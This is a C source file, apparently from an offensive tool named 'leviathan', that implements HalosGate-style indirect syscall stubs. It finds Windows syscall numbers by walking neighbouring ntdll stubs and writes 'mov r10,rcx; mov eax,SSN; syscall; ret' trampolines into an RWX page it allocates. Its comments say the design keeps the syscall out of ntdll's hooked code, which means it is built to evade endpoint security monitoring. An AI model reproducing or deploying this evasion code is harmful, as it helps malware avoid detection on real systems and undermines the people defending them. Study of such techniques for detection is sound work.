#include "../include/leviathan.h"
/*
 * indirect_syscalls.c — HalosGate/HellsHall indirect syscall stubs.
 * Resolves SSN by neighbor-walking ntdll stubs (no direct call into ntdll
 * .text). Emits `mov r10,rcx; mov eax,SSN; syscall; ret` into a private
 * RWX page so the syscall instr itself is never in ntdll's hooked .text.
 */
typedef struct _SYSCALLSTUB{u8 mov_r10_rcx[3];u8 mov_eax[1];u32 ssn;u8 syscall_ret[3];}SYSCALLSTUB;
static u8*lv_stub_page=0;
static u32 lv_resolve_ssn(const char*name){
 HMODULE n=GetModuleHandleA("ntdll.dll");if(!n)return 0;
 u8*exp=(u8*)GetProcAddress(n,name);if(!exp)return 0;
 if(exp[0]==0x4C&&exp[1]==0x8B&&exp[2]==0xD1&&exp[3]==0xB8)return *(u32*)(exp+4);
 /* neighbor walk — HalosGate */
 for(int i=1;i<500;i++){
  u8*up=exp-(i*32),*dn=exp+(i*32);
  if(up[0]==0x4C&&up[1]==0x8B&&up[2]==0xD1&&up[3]==0xB8)return (*(u32*)(up+4))+i;
  if(dn[0]==0x4C&&dn[1]==0x8B&&dn[2]==0xD1&&dn[3]==0xB8)return (*(u32*)(dn+4))-i;
 }
 return 0;
}
void*lv_stealth5_indirect_syscall(const char*name){
 if(!lv_stub_page)lv_stub_page=(u8*)VirtualAlloc(0,0x1000,0x3000,0x40);
 u32 ssn=lv_resolve_ssn(name);if(!ssn||!lv_stub_page)return 0;
 static u32 slot=0;SYSCALLSTUB*s=(SYSCALLSTUB*)(lv_stub_page+slot*16);slot++;
 s->mov_r10_rcx[0]=0x4C;s->mov_r10_rcx[1]=0x8B;s->mov_r10_rcx[2]=0xD1;
 s->mov_eax[0]=0xB8;s->ssn=ssn;
 s->syscall_ret[0]=0x0F;s->syscall_ret[1]=0x05;s->syscall_ret[2]=0xC3;
 return s;
}
